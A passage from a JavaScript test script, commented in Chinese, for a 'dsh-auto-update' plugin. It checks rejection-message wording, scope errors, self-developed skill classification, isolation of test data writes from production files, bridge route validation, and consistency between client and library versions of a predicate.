      cachedSourceIsStale({ verdict: 'unknown', name: 'x', reason: '15 个集合仓库里没有同名目录' }) === false)
    ok('自愈：reason 不是字符串时不判断（无证据不否决）',
      cachedSourceIsStale({ verdict: 'found', name: 'x', path: 'skills/x/SKILL.md', similarity: 0.9, reason: null }) === false)
    ok('自愈：「null」二字只是文字，不拦',
      cachedSourceIsStale({ verdict: 'unknown', name: 'x', reason: '上游 name 写成 null' }) === false)
    ok('自愈：空 hit 不炸', cachedSourceIsStale(null) === false)
    // 静态：判据必须跑在 verdict 分支**之前**，否则 unknown 那 38 条永远轮不到
    ok('自愈：泄漏判据排在 verdict 判定之前',
      ssrc.indexOf('REASON_LEAK_RE.test') < ssrc.indexOf("hit.verdict !== 'found'"),
      `${ssrc.indexOf('REASON_LEAK_RE.test')} < ${ssrc.indexOf("hit.verdict !== 'found'")}`)

    // ── 否定型 verdict 的文案：不得把 undefined 推给用户 ──────────────────
    // 2026-12-16 真机：三条自研 skill 被路径名闸拒后，面板 reason 直接显示
    // 「最高 undefined < 门限 0.55」—— `identity-mismatch` 没有 `best` 字段，
    // 而四处拼接都写了裸插值。这里把这个类固定住：**每个 verdict 的文案都不许
    // 出现 `undefined` / `NaN` / `null`**。
    const { describeRejection } = S
    const verdicts = [
      { verdict: 'identity-mismatch', pathRejected: [{ repo: 'a/b', stem: 'x' }] },
      { verdict: 'identity-mismatch', identityRejected: [{ repo: 'a/b', upstreamName: 'o' }] },
      { verdict: 'identity-mismatch' },
      { verdict: 'no-match', best: 0.512 },
      { verdict: 'no-match' },
      { verdict: 'unreachable', attempted: 3, unreachable: 3 },
      { verdict: 'all-gone', notFound: 4, attempted: 4 },
      { verdict: 'no-skill-md', rejected: ['a'] },
      { verdict: 'too-short' },
      { verdict: 'some-future-verdict' },
    ]
    const leaks = verdicts.filter((v) => /undefined|NaN|null/.test(describeRejection(v)))
    ok('文案：任何 verdict 都不漏 undefined/NaN/null', leaks.length === 0,
      leaks.map((v) => `${v.verdict}: ${describeRejection(v)}`).join(' | '))
    ok('文案：identity-mismatch 说明是哪一种拒绝（路径名）',
      /目录/.test(describeRejection(verdicts[0])), describeRejection(verdicts[0]))
    ok('文案：identity-mismatch 说明是哪一种拒绝（上游 name）',
      /name:/.test(describeRejection(verdicts[1])), describeRejection(verdicts[1]))
    ok('文案：未知 verdict 也不空口', describeRejection(verdicts[9]).length > 0)

    // 静态：四处拼接都改走统一映射，不再有裸 `picked.best` 插值
    // 只看**代码行**：注释里必须能描述这个缺陷（否则写不出文档），
    // 但一行代码里出现 `\${picked.best}` 就是真回归。
    const codeLines = ssrc.split('\n').filter((l) => !/^\s*(\*|\/\/|\/\*)/.test(l))
    const badInterp = codeLines.filter((l) => /\$\{picked\.best\}/.test(l))
    ok('文案：代码里没有裸 ${picked.best} 插值（注释不算）',
      badInterp.length === 0, badInterp.slice(0, 2).join(' || '))
    ok('文案：describeRejection 被至少 4 处调用',
      (ssrc.match(/describeRejection\(/g) || []).length >= 5,
      (ssrc.match(/describeRejection\(/g) || []).length + ' 处（含定义）')
  }
  // identity-mismatch 现在在 describeRejection() 的 switch 里，不再是一条三元。
  ok('身份闸：verdict 名字进得去下游说明链',
    /case 'identity-mismatch':/.test(ssrc) && ssrc.includes('describeRejection'))
  ok('身份闸：不得用「必须有 name 才参与」的反向写法',
    !/if\s*\(\s*upstreamName\s*\)\s*\{?\s*kept\.push/.test(ssrc))
}

console.log('')
// ── 作用域判据：抓 `ReferenceError: xxx is not defined` ──────────────────
//
// 为什么这条必须存在：上面那些断言**全是字符串/正则匹配**。2026-12-15 真机
// `auto_update_apply` 报 `actions is not defined`，而一条都没红 —— 因为 `actions`
// 这个标识符在文件里确实存在（inject 回调里声明、apply 直接作用域里引用），
// 只有「声明的作用域不包含引用的作用域」才算 bug，字符串匹配看不见作用域。
//
// 阳性对照不是摆设：`tmp/check_scope.mjs --self-test` 自带 10 条自检，
// 其中一条就是这次缺陷的同构形态。没有那一步，「CLEAN」与「检查器坏了」等价。
{
  const { checkSource } = await import('./check_scope.mjs')
  const scopeTargets = [
    '../plugins/dsh-auto-update/index.js',
    '../plugins/dsh-auto-update/client.js',
    ...['actions', 'audit-job', 'badversions', 'bridge', 'categorize', 'collection-repos',
      'inplace-git', 'inventory', 'probe', 'skill-source', 'skillfront', 'skillhub',
      'skills-sh', 'update', 'web-source'].map((n) => `../plugins/dsh-auto-update/lib/${n}.js`),
  ]
  let scopeBad = 0
  const detail = []
  for (const rel of scopeTargets) {
    const p = fileURLToPath(new URL(rel, import.meta.url))
    const hits = checkSource(readFileSync(p, 'utf8'), rel)
    if (hits.length) {
      scopeBad += hits.length
      detail.push(`${rel}:${hits[0].line} ${hits.map((h) => h.name).join(',')}`)
    }
  }
  ok('作用域：全部插件文件无未声明标识符', scopeBad === 0, detail.join(' | ') || 'clean')

  // 阳性对照：把真缺陷的形态喂进去，必须报出来。否则这条断言恒真。
  const probe = checkSource(`
function apply(ctx) {
  ctx.inject(['webServer'], () => { const actions = { run() {} } })
  return () => actions.run
}
export { apply }
`, 'probe.js')
  ok('作用域：跨作用域引用被抓到（阳性对照）', probe.some((r) => r.name === 'actions'), JSON.stringify(probe))
}

/* ══ 41. 人工归类必须是结论，不是装饰（self-developed 要短路） ══════════════
 *
 * 2026-12-15 真机：用户点过「标为自研」的 21 条 skill，`classification` 确实
 * 出现在行上（面板渲染「自研」徽标），但 `state` 照样走完「查 GitHub → 查
 * skills.sh → 网页搜索」，最后停在 `unknown`。三个后果都是可观测的：
 *   · 每轮白烧 sourceLookupBudget（全体共享，真正查得到的行因此没机会）；
 *   · 面板 counts 里 unknown 计入 actionable → 「N 条需要处理」永远清不掉；
 *   · 头部注释说「面板据此收进无需更新分组」，而分组按 state 聚合 —— 那句话
 *     描述的行为从未存在过。
 *
 * 判据必须是**行为级**的：断言 state 本身，不是断言源码里有没有那段 if。
 */
{
  const { judge } = await import('../plugins/dsh-auto-update/lib/update.js')
  const skillRow = { name: 'gate-own-skill', kind: 'skill', dir: 'C:/no/such/dir', version: null }
  const baseCtx = (overrides) => ({
    deps: {}, cache: {}, overrides, ttlMs: 3600000, force: false, profile: 'gate',
  })

  // 阳性：标了自研 → 必须收敛成 local-only，且徽标仍在。
  const marked = await judge(skillRow, baseCtx({
    'gate-own-skill': { _kind: 'self-developed', _reason: '门禁造的自研条目' },
  }), { dryRun: true })
  ok('自研：state 收敛成 local-only（不再白烧反查预算）', marked.state === 'local-only', String(marked.state))
  ok('自研：分类徽标仍在（面板要显示「自研」）', marked.classification === 'self-developed', String(marked.classification))
  ok('自研：note 带出人工写的原因', /门禁造的自研条目/.test(String(marked.note || '')), String(marked.note || ''))
  ok('自研：remedy 明确不可自动（没有上游可升级）',
    marked.remedy && marked.remedy.auto === 'never', JSON.stringify(marked.remedy))

  // 阴性对照：没标 → 必须仍走完整反查（不能把「没查」当成「没有上游」）。
  const unmarked = await judge(skillRow, baseCtx({}), { dryRun: true })
  ok('自研（阴性对照）：未标注的仍走反查，不得塌成 local-only',
    unmarked.state !== 'local-only', String(unmarked.state))
  ok('自研（阴性对照）：未标注时没有分类徽标', !unmarked.classification, String(unmarked.classification))

  // 边界：同时记了上游坐标与 _kind 时，**上游优先**（recordManualSource 允许两者共存，
  // 那种语义是「记了上游、顺手标了类别」，仍应按上游判有没有更新）。
  const both = await judge(skillRow, {
    ...baseCtx({ 'gate-own-skill': { _kind: 'self-developed', upstream: 'psf/requests' } }),
    deps: {
      // 上游查询注入成「查不动」，只要证明它**确实被调用了**
      upstreamLatest: async () => ({ latest: null, error: 'gate-injected' }),
      skillhubLatest: async () => ({ latest: null, error: null, status: 200 }),
      skillhubIdentities: async () => ({ ok: true, identities: [], error: null }),
    },
  }, { dryRun: true })
  ok('自研（边界）：有上游坐标时不短路', both.state !== 'local-only',
    `${both.state} upstream=${both.upstream}`)

  // 源码级护栏：短路必须排在所有上游查询**之前**（放在后面等于没放）。
  // 根目录在本块内自行解析，不复用别处的 `_REPO` —— 它声明在上一个块作用域里，
  // 块外不可见（2026-12-15 踩过：`ReferenceError: _REPO is not defined`）。
  const _repo41 = dirname(dirname(fileURLToPath(import.meta.url)))
  const _src41 = readFileSync(join(_repo41, 'plugins/dsh-auto-update/lib/update.js'), 'utf8')
  const _short = _src41.indexOf('if (probe.classification && !upstream)')
  const _mcpBranch = _src41.indexOf("if (entry.kind === 'mcp')")
  ok('自研：短路点排在 MCP/Skill 分支之前',
    _short > 0 && _mcpBranch > 0 && _short < _mcpBranch,
    `short=${_short} mcp=${_mcpBranch}`)
}

// ══════════════════════════════════════════════════════════════════════
// 数据目录隔离：临时脚本不许写生产账本/快照（2026-12-16）
// ══════════════════════════════════════════════════════════════════════
//
// 事故：`tmp/` 下二十多个脚本 import 了插件却没设 `DSH_AUTO_UPDATE_DATA`，
// 于是 142 条 `probe-skill` 假收据写进了用户的真实 `receipts.jsonl`，每条
// 都是 `ok:false` —— 之后读收据的人会以为这些 skill 真的装过并失败了。
//
// 根因不是「有人忘了设环境变量」，而是**忘了也不报错**。所以修法放在
// `lib/update.js` 求值时：看 `argv[1]` 是否落在 `tmp/` 段下，是就自动把
// **写**重定向到 `<脚本目录>/.autoupdate-test-data`，而**读**仍穿透到生产
// （否则端到端判据拿不到真上游坐标，会以「防污染」之名废掉功能 —— 实测
// 第一版就是这样让 gate_auto_update_ui 的 5 条端到端断言全红）。
//
// 这里钉四件事，任何一条被改回去都必须红：
//   1. `resolveDataDir` 与 `readPath` 都在源码里（结构存在，不是恒真）
//   2. `resolveDataDir` 认 `tmp/` 段（前缀不变）
//   3. 隔离时三个写路径都落在隔离目录、且 `READ_DIR` 仍是生产
//   4. 阴性对照：环境变量显式给值时，写路径必须follow它（不许覆盖用户意图）
{
  const _repoIso = dirname(dirname(fileURLToPath(import.meta.url)))
  const _srcIso = readFileSync(join(_repoIso, 'plugins/dsh-auto-update/lib/update.js'), 'utf8')
  ok('隔离: resolveDataDir 存在', /function resolveDataDir\s*\(/.test(_srcIso))
  ok('隔离: readPath 存在（读穿）', /function readPath\s*\(/.test(_srcIso))
  ok('隔离: 判据看 argv[1] 的 tmp 段',
    /process\.argv\[1\]/.test(_srcIso) && /tmp/.test(_srcIso))
  // 写路径必须经 writePath，不许再有「模块顶层 dataPath 一次算好读写两路」
  ok('隔离: 写路径统一走 writePath',
    /CACHE_FILE = writePath\(/.test(_srcIso) &&
    /RESULT_FILE = writePath\(/.test(_srcIso) &&
    /RECEIPT_FILE = writePath\(/.test(_srcIso))
  ok('隔离: 模块顶层不再缓存读路径（读必须每次求值）',
    !/_cache\.read/.test(_srcIso) && !/_result\.read/.test(_srcIso),
    '_cache.read/_result.read 会把读路径钉死在模块求值时刻')
  // 行为级：真起一个 tmp 下的子进程，问它自己的写路径落在哪
  try {
    const { execFileSync } = await import('node:child_process')
    const probeFile = join(dirname(fileURLToPath(import.meta.url)), '_iso_probe.mjs')
    // 探针必须同时回答两件事：写路径落在哪、以及**读穿**是否真的读到了生产。
    // 只报路径不够 —— 变异体「把 read 路径在模块顶层一次算好」不改变任何路径字段，
    // 只在运行期让 loadCache() 读到一个空目录。2026-12-16 实测该变异体曾 SURVIVED。
    writeFileSync(probeFile, [
      "import { existsSync } from 'node:fs'",
      "import { DATA_ROOT, CACHE_PATH, RECEIPT_PATH, loadCache, loadLastAudit, RESULT_PATH } from '../plugins/dsh-auto-update/lib/update.js'",
      "const cache = loadCache()",
      "const audit = loadLastAudit()",
      "console.log(JSON.stringify({",
      "  root: DATA_ROOT, cache: CACHE_PATH, receipt: RECEIPT_PATH, result: RESULT_PATH,",
      "  ownCacheExists: existsSync(CACHE_PATH), ownResultExists: existsSync(RESULT_PATH),",
      "  cacheEntries: Object.keys(cache.entries || {}).length,",
      "  auditRows: Array.isArray(audit?.rows) ? audit.rows.length : 0,",
      "}))",
    ].join('\n'), 'utf8')
    // 先清掉隔离目录：否则上一轮的写幸存下来，读穿就成了「读自己」而不是「读生产」。
    try { rmSync(join(dirname(probeFile), '.autoupdate-test-data'), { recursive: true, force: true }) } catch {}
    try {
      const env = { ...process.env }
      delete env.DSH_AUTO_UPDATE_DATA
      const outIso = execFileSync(process.execPath, [probeFile], { encoding: 'utf8', env, timeout: 30000 })
      const iso = JSON.parse(outIso.trim().split('\n').pop())
      ok('隔离(行为): tmp 子进程的写路径落在 .autoupdate-test-data',
        /\.autoupdate-test-data/.test(iso.root),
        iso.root)
      ok('隔离(行为): 收据也跟着隔离', /\.autoupdate-test-data/.test(iso.receipt), iso.receipt)
      // 读穿：隔离目录刚被清空，所以这两个数字只能来自生产目录。
      // 这一条专门盯「把 read 路径在模块求值时定死」的变异体。
      ok('隔离(行为): 缓存读穿到生产（隔离目录为空仍能读到）',
        iso.ownCacheExists === false && iso.cacheEntries > 0,
        `ownCacheExists=${iso.ownCacheExists} entries=${iso.cacheEntries}`)
      ok('隔离(行为): 审计快照读穿到生产', iso.auditRows > 0, `rows=${iso.auditRows}`)
      // 阴性对照：显式环境变量必须优先（用户/门禁自己的选择不许被覆盖）
      const outExp = execFileSync(process.execPath, [probeFile], {
        encoding: 'utf8', env: { ...env, DSH_AUTO_UPDATE_DATA: 'C:/tmp/explicit-ci' }, timeout: 30000,
      })
      const exp = JSON.parse(outExp.trim().split('\n').pop())
      ok('隔离(阴性): 显式 DSH_AUTO_UPDATE_DATA 优先', exp.root.replace(/\\/g, '/') === 'C:/tmp/explicit-ci', exp.root)
    } finally {
      try { rmSync(probeFile, { force: true }) } catch {}
    }
  } catch (e) {
    ok('隔离(行为): 子进程探针可运行', false, String(e && e.message || e).slice(0, 200))
  }
}

/* ══ 42. dry-run 的文案必须指向一条真能走通的路 ══════════════════════════════
 *
 * 2026-12-16 真机：`POST /api/dsh-auto-update/apply {dryRun:true}` 回的 note 是
 * 「确认无误后传 confirm:true 才会真正执行」。但同一插件的 bridge 用
 * rejectUnknownKeys 只放行 names/type/dryRun，**confirm 会被当未知字段拒掉**：
 *     {"ok":false,"error":"unknown field(s): confirm — this endpoint accepts only names, type, dryRun"}
 * 于是这条 note 同时错两次：它指的路走不通，而真正能走通的路（去掉 dryRun）
 * 它一个字没提。用户按提示操作必然失败，删掉 confirm 反而真动手 —— 这正是
 * 「文案引导用户走向危险路径」的形态，不能只当错别字。
 *
 * 判据分两层，缺一不可：
 *   ① 静态：note 里不得再出现 confirm:true 这类本通道不接受的说法；
 *   ② 行为：把「面板真会发的 body」与「按旧文案会发的 body」分别喂给真实
 *      bridge 路由，断言前者被接受、后者被拒 —— 证明文案与实现确实相反。
 *      只断言字符串会把「文案改了但通道也改了」误判成通过。
 */
{
  const { readFileSync: rf } = await import('node:fs')
  const idxSrc = rf(fileURLToPath(new URL('../plugins/dsh-auto-update/index.js', import.meta.url)), 'utf8')

  // ① 静态：旧的误导措辞必须消失；新文案必须同时说清两条真路径。
  ok('dry-run 文案: 不再声称本通道要 confirm:true',
    !/确认无误后传\s*confirm:true\s*才会真正执行/.test(idxSrc),
    (idxSrc.match(/确认无误后传.{0,24}/) || [''])[0])
  ok('dry-run 文案: 说清「去掉 dryRun 就是真执行」',
    /去掉\s*dryRun\s*才是真执行/.test(idxSrc), '')
  ok('dry-run 文案: 说清工具那条路是 auto_update_apply(confirm:true)',
    /auto_update_apply\(confirm:true\)/.test(idxSrc), '')
  ok('dry-run 文案: 明确本通道不接受 confirm 字段',
    /本通道不接受\s*confirm\s*字段/.test(idxSrc), '')

  // ② 行为：把两条 body 分别喂给**真实的** makeBridgeRoutes（deps 人造，
  //    路由与校验逻辑是真代码）。只断言字符串会把「文案改了但通道也改了」
  //    误判成通过，所以这一层必须是行为级。
  const { makeBridgeRoutes } = await import('../plugins/dsh-auto-update/lib/bridge.js')
  const calls = []
  const route = makeBridgeRoutes({
    status: async () => ({ ok: true }),
    audit: async () => ({ ok: true, rows: [] }),
    apply: async (args) => { calls.push(args); return { dryRun: args.dryRun === true, wouldRun: [] } },
    toggle: async () => ({ ok: true }), remove: async () => ({ ok: true }),
    findSource: async () => ({ ok: true }), recordSource: async () => ({ ok: true }),
    config: async () => ({ ok: true }), setConfig: async () => ({ ok: true }),
  }).find((r) => r.path === '/api/dsh-auto-update/apply')
  ok('dry-run 通道: apply 路由已装配', Boolean(route), route ? route.path : 'missing')

  // 假 req/res：readJsonBody 用 for-await 读 req，writeJson 用 statusCode/end。
  const hit = async (body) => {
    const payload = Buffer.from(JSON.stringify(body))
    const req = Object.assign(
      (async function* () { yield payload })(),
      { method: 'POST', headers: { host: '127.0.0.1' }, socket: { remoteAddress: '127.0.0.1' } },
    )
    let out = ''
    const res = {
      statusCode: 0,
      setHeader() {},
      end(chunk) { out += String(chunk ?? '') },
    }
    await route.handler(req, res)
    try { return JSON.parse(out) } catch { return { ok: false, error: 'unparsable: ' + out.slice(0, 120) } }
  }

  const panelBody = await hit({ dryRun: true })            // 面板「试运行」真发的
  ok('dry-run 通道: 面板的 body（只有 dryRun）被接受',
    panelBody.ok === true, JSON.stringify(panelBody).slice(0, 160))

  const oldDocBody = await hit({ confirm: true, dryRun: true })   // 按旧文案发的
  ok('dry-run 通道: 旧文案的 body（带 confirm）被拒 —— 证明那条 hint 曾指向死路',
    oldDocBody.ok === false && /unknown field\(s\):\s*confirm/.test(String(oldDocBody.error)),
    String(oldDocBody.error).slice(0, 160))

  // ③「去掉 dryRun 就是真执行」必须在实现里成立，否则新文案同样是假话。
  calls.length = 0
  const realBody = await hit({})
  ok('dry-run 通道: 去掉 dryRun 后真的进入执行（dryRun 透传为 false 而非 undefined）',
    realBody.ok === true && calls.length === 1 && calls[0].dryRun === false,
    JSON.stringify(calls).slice(0, 160))

  // ④ 负向：body 不是对象时必须被挡（否则 rejectUnknownKeys 的分支失效）。
  const arrBody = await hit([])
  ok('dry-run 通道: 数组 body 被拒（不能当空对象放行）',
    arrBody.ok === false && /must be a JSON object/.test(String(arrBody.error)),
    String(arrBody.error).slice(0, 120))
}

// ── 44. 批量 record-source：52 条无上游 skill 必须能一次标完 ────────────
//
// 缺陷（2026-12-16 实测）：本机 297 条 skill 里有 74 条卡在 unknown，其中 52 条
// 的 note 是「没有 sidecar，GitHub 上也没有同名的 SKILL.md」—— 它们**本来
// 就没有上游**（逐条勘察：只有 6 条正文里引用了别人的仓库，46 条完全无迹可寻）。
// 用户原话是「有一小部分 skill 是自己的」，这个集合会持续存在，而「标为自研」
// 只认单个 name —— 要清掉「52 条需要处理」得点 52 次，每次还会重跑一遍，
// 那不是可用性问题，是功能不成立。
{
  const { makeBridgeRoutes } = await import('../plugins/dsh-auto-update/lib/bridge.js')
  const written = []
  const routes = makeBridgeRoutes({
    status: async () => ({}), audit: async () => ({}), apply: async () => ({}),
    toggle: async () => ({ ok: true }), remove: async () => ({ ok: true }),
    findSource: async () => ({}),
    recordSource: async (rec) => {
      written.push(rec)
      // 与真实的 recordManualSource 同一条收支判据：没有坐标也没有 kind = 没有事实。
      if (!rec.repo && !rec.upstream && !rec.kind) {
        return { written: false, name: rec.name, reason: '既没有上游坐标，也没有人工归类（_kind）' }
      }
      return { written: true, name: rec.name, reason: 'ok' }
    },
    config: async () => ({}), setConfig: async () => ({}),
  })
  const rs = routes.find((r) => r.path === '/api/dsh-auto-update/record-source')
  ok('batch-record: record-source 路由已装配', Boolean(rs), rs ? rs.path : 'missing')

  const hitRs = async (body) => {
    const payload = Buffer.from(JSON.stringify(body))
    const req = Object.assign(
      (async function* () { yield payload })(),
      { method: 'POST', headers: { host: '127.0.0.1' }, socket: { remoteAddress: '127.0.0.1' } },
    )
    let out = ''
    const res = { statusCode: 0, setHeader() {}, end(c) { out += String(c ?? '') } }
    await rs.handler(req, res)
    try { return JSON.parse(out) } catch { return { ok: false, error: 'unparsable: ' + out.slice(0, 120) } }
  }

  // ① 单条必须保持**扁平**形状：面板单行按钮与既有调用方按顶层
  //    r.ok / r.reason 读，包成 results 会把它们全打断。
  written.length = 0
  const one = await hitRs({ name: 'solo', kind: 'self-developed', ackAt: '2026-01-01T00:00:00Z' })
  ok('batch-record: 单条仍是扁平返回（顶层 ok/name/reason，无 results 包裹）',
    one.ok === true && one.name === 'solo' && one.results === undefined,
    JSON.stringify(one).slice(0, 140))

  // ② 批量：一次请求写 N 条，逐条结果都在。
  written.length = 0
  const many = await hitRs({ names: ['s1', 's2', 's3'], kind: 'self-developed', ackAt: '2026-01-01T00:00:00Z' })
  ok('batch-record: 一次请求写入 3 条',
    many.ok === true && many.okCount === 3 && (many.results || []).length === 3,
    JSON.stringify(many).slice(0, 160))
  ok('batch-record: 三条都真的落到 recordSource',
    written.length === 3 && written.every((w) => w.kind === 'self-developed'),
    written.map((w) => w.name + ':' + w.kind).join(','))

  // ③ 批量**带坐标**必须被拒：把一个 repo 套到 50 条上等于批量伪造来源。
  //    这条是安全边界，不是风格问题。
  written.length = 0
  const withRepo = await hitRs({ names: ['p1', 'p2'], kind: 'self-developed', repo: 'owner/repo' })
  ok('batch-record: 批量带 repo 被拒（不得批量伪造上游坐标）',
    withRepo.ok === false && /不能带\s*repo/.test(String(withRepo.error)),
    String(withRepo.error).slice(0, 140))
  ok('batch-record: 被拒时一条都没写进去',
    written.length === 0, 'wrote=' + written.length)

  // ④ name 与 names 同时给：模棱两可，必须拒（不猜用户要哪条路）。
  const both = await hitRs({ name: 'a', names: ['b'], kind: 'self-developed' })
  ok('batch-record: name 与 names 同时给被拒',
    both.ok === false && /either name .* or names/.test(String(both.error)),
    String(both.error).slice(0, 120))

  // ⑤ 空 names[] 被拒（空批量几乎总是 UI bug，不该静默成功）。
  const empty = await hitRs({ names: [], kind: 'self-developed' })
  ok('batch-record: 空 names[] 被拒',
    empty.ok === false && /empty array/.test(String(empty.error)),
    String(empty.error).slice(0, 120))

  // ⑥ 既无 kind 也无坐标：真实的 recordManualSource 会回 written:false，
  //    路由必须把它投影成 ok:false（面板据此显示红字，而不是"记好了"）。
  written.length = 0
  const noFacts = await hitRs({ names: ['n1'], ackAt: '2026-01-01T00:00:00Z' })
  ok('batch-record: 无事实（无 kind 无坐标）报 ok:false 而不是静默成功',
    noFacts.ok === false, JSON.stringify(noFacts).slice(0, 140))
}

// ── 45. 自研判据：lib/self-made.js 是权威，client.js 是镜像 ──────────────
//
// 「标为自研」有两个入口（行内按钮、批量工具栏），而写错的代价**不可逆**：
// `record-source` 落盘后 `applyOverride` 会让这一行再也不会去反查上游，
// 所以「有上游的行被标成自研」= 用一个假结论永久换掉一个真事实。
//
// client.js 是脚本文本（`window.__ModuleLoader__.load`），`import` 不到 lib，
// 只能放一份镜像。所以这一节的判据分两层：
//   ① lib 里那份实现本身的行为（可注入、逐例可枚举）；
//   ② 两张表（verdict 清单、判据用例）在 lib 与 client 之间的**一致性**。
// 没有②，镜像漂移就是静默的 —— 而漂移的表现是「有些行只能一条一条点」。
{
  const { canMarkSelfMade, bareRepo, SELF_MADE_VERDICTS } =
    await import('../plugins/dsh-auto-update/lib/self-made.js')

  // ── ① bareRepo 归一化：形状不对的值不能被当成坐标 ──
  const repoCases = [
    ['github:Owner/Repo', 'owner/repo'],
    ['Owner/Repo.git', 'owner/repo'],
    ['Owner/Repo/', 'owner/repo'],
    ['psf/requests', 'psf/requests'],
    ['  psf/requests  ', 'psf/requests'],
    ['', null],
    [null, null],
    ['这是个本地脚本', null],
    ['https://github.com/a/b', null],
    ['a/b/c', null],
  ]
  for (const [input, want] of repoCases) {
    const got = bareRepo(input)
    ok(`self-made: bareRepo(${JSON.stringify(input)}) === ${JSON.stringify(want)}`,
      got === want, 'got=' + JSON.stringify(got))
  }

  // ── ② canMarkSelfMade 的全部边界 ──
  const cases = [
    // [src, row, want, 说明]
    [{ verdict: 'unknown' }, null, true, 'unknown 且无坐标 → 可标'],
    [{ verdict: 'local' }, null, true, 'local → 可标'],
    [{ verdict: 'no-match' }, null, true, 'no-match → 可标'],
    [{ verdict: 'unknown', repo: 'a/b' }, null, false, 'unknown 但带 repo → 不可标'],
    [{ verdict: 'unknown', path: 'skills/x' }, null, false, 'unknown 但带 path → 不可标'],
    [{ verdict: 'unknown', repo: '一句人话' }, null, true, '垃圾 repo 不算坐标 → 可标'],
    [{ verdict: 'market' }, null, false, 'market 有商品页 → 不可标'],
    [{ verdict: 'found', repo: 'a/b' }, null, false, 'found 已查到上游 → 不可标'],
    [null, null, false, '没有来源结论 → 不可标'],
    [{}, null, false, 'verdict 缺失 → 不可标'],
    [{ verdict: 'unknown' }, { repo: 'a/b' }, false, '行上带 repo → 不可标'],
    [{ verdict: 'unknown' }, { sourcePath: 'p/q' }, false, '行上带 sourcePath → 不可标'],
    [{ verdict: 'unknown' }, {}, true, '行是空对象 → 可标'],
  ]
  for (const [src, row, want, why] of cases) {
    const got = canMarkSelfMade(src, row)
    ok(`self-made: ${why}`, got === want, 'got=' + JSON.stringify(got) + ' want=' + want)
  }

  // ── ③ verdict 清单：market / found 必须不在其中 ──
  ok('self-made: SELF_MADE_VERDICTS 不含 market（有商品页就不能标自研）',
    !SELF_MADE_VERDICTS.includes('market'), SELF_MADE_VERDICTS.join(','))
  ok('self-made: SELF_MADE_VERDICTS 不含 found（已查到上游）',
    !SELF_MADE_VERDICTS.includes('found'), SELF_MADE_VERDICTS.join(','))

  // ── ④ 镜像一致性：client.js 里的清单必须与 lib 逐项相同 ──
  const clientSrc = readFileSync(new URL('../plugins/dsh-auto-update/client.js', import.meta.url), 'utf8')
  const m = /const SELF_MADE_VERDICT_LIST = \[([^\]]*)\]/.exec(clientSrc)
  ok('self-made: client.js 里有可解析的 SELF_MADE_VERDICT_LIST', Boolean(m),
    m ? 'found' : 'missing')
  const clientList = m
    ? m[1].split(',').map((x) => x.trim().replace(/^'|'$/g, '')).filter(Boolean)
    : []
  ok('self-made: client 与 lib 的 verdict 清单逐项相同',
    clientList.length === SELF_MADE_VERDICTS.length
      && clientList.every((v, i) => v === SELF_MADE_VERDICTS[i]),
    'client=[' + clientList.join(',') + '] lib=[' + SELF_MADE_VERDICTS.join(',') + ']')

  // ── ⑤ 两个调用点都必须走同一个函数（防止有人再写回 inline 判据）──
  //   行内原来是 `SELF_MADE_VERDICTS.has(src.verdict) && !src.repo && !src.path`，
  //   批量只判字符串非空 —— 两者对「垃圾 repo」的结论相反。现在必须都调函数。
  ok('self-made: 行内「标为自研」调 canMarkSelfMade(src, row)',
    /canMarkSelfMade\(src, row\)/.test(clientSrc), 'occurrences=' + (clientSrc.match(/canMarkSelfMade\(src, row\)/g) || []).length)
  ok('self-made: 批量工具栏调同一个 canMarkSelfMade',
    /selectedRows\.filter\(\(r\) => canMarkSelfMade\(/.test(clientSrc), 'missing batch call')
  ok('self-made: 不再有 inline 的 `&& !src.repo && !src.path` 判据',
    !/&& !src\.repo && !src\.path/.test(clientSrc), 'inline predicate still present')

  // ── ⑥ 批量写盘必须是**一次**请求（52 次单条 = 52 次全量审计）──
  ok('self-made: 批量走 names[] 而非 for-loop 单条',
    /names: picked\.map\(\(x\) => x\.name\)/.test(clientSrc), 'missing names[] call')

  // ── ⑦ **行为**等价：把 client 里那份镜像我求值一遍，跑同一张用例表 ──
  //
  // ⑤ 只证明「两个调用点都调了 canMarkSelfMade」，⑥ 只证明「批量走 names[]」。
  // 但镜像本身**算得对不对**，前面几条全都没验 —— 而 client.js 是脚本文本，
  // 它那份实现完全可能与 lib 漂移（比如把 `!hasRepo && !hasPath` 写成 `hasRepo`）。
  // 那种漂移不会让任何断言变红，只会让面板对某些行给出相反结论。
  //
  // 所以这里把 client 里的定义**抠出来求值**，再把与 ② 完全相同的用例表喂给它，
  // 逐例比对两份实现的返回值。抠不出来（改了写法）也算 FAIL —— 判据消失比判据
  // 变红更危险。
  {
    const grab = (re, label) => {
      const m = re.exec(clientSrc)
      ok(`self-made: 能从 client.js 抠出 ${label}（抠不出就说明写法变了，判据失效）`,
        Boolean(m), m ? `len=${m[0].length}` : 'not found')
      return m ? m[0] : null
    }
    const bareSrc = grab(/const bareRepo = \(v\) => \{[\s\S]*?\n    \}/, 'bareRepo')
    const canSrc = grab(/const canMarkSelfMade = \(src, row\) => \{[\s\S]*?\n    \}/, 'canMarkSelfMade')
    const listSrc = grab(/const SELF_MADE_VERDICT_LIST = \[[^\]]*\]/, 'SELF_MADE_VERDICT_LIST')

    if (bareSrc && canSrc && listSrc) {
      // 在隔离作用域里求值：client 的这两段只依赖 bareRepo 与 SELF_MADE_VERDICTS。
      const build = new Function(`${listSrc}
        const SELF_MADE_VERDICTS = new Set(SELF_MADE_VERDICT_LIST)
        ${bareSrc}
        ${canSrc}
        return { bareRepo, canMarkSelfMade, SELF_MADE_VERDICTS }`)
      const mirror = build()

      ok('self-made: 镜像的 SELF_MADE_VERDICTS 与 lib 逐项相同',
        mirror.SELF_MADE_VERDICTS.size === SELF_MADE_VERDICTS.length
          && SELF_MADE_VERDICTS.every((v) => mirror.SELF_MADE_VERDICTS.has(v)),
        'mirror=[' + [...mirror.SELF_MADE_VERDICTS].join(',') + ']')

      // 同一张 bareRepo 用例表
      for (const [input, want] of repoCases) {
        const got = mirror.bareRepo(input)
        ok(`self-made 镜像: bareRepo(${JSON.stringify(input)}) === ${JSON.stringify(want)}`,
          got === want, 'got=' + JSON.stringify(got))
      }

      // 同一张 canMarkSelfMade 用例表 —— 这是**两份实现的逐例对撞**
      for (const [src, row, want, why] of cases) {
        const got = mirror.canMarkSelfMade(src, row)
        ok(`self-made 镜像: ${why}`, got === want,
          'mirror=' + JSON.stringify(got) + ' lib=' + JSON.stringify(canMarkSelfMade(src, row)) + ' want=' + want)
        ok(`self-made 镜像与 lib 结论一致: ${why}`,
          got === canMarkSelfMade(src, row),
          'mirror=' + JSON.stringify(got) + ' lib=' + JSON.stringify(canMarkSelfMade(src, row)))
      }
    }
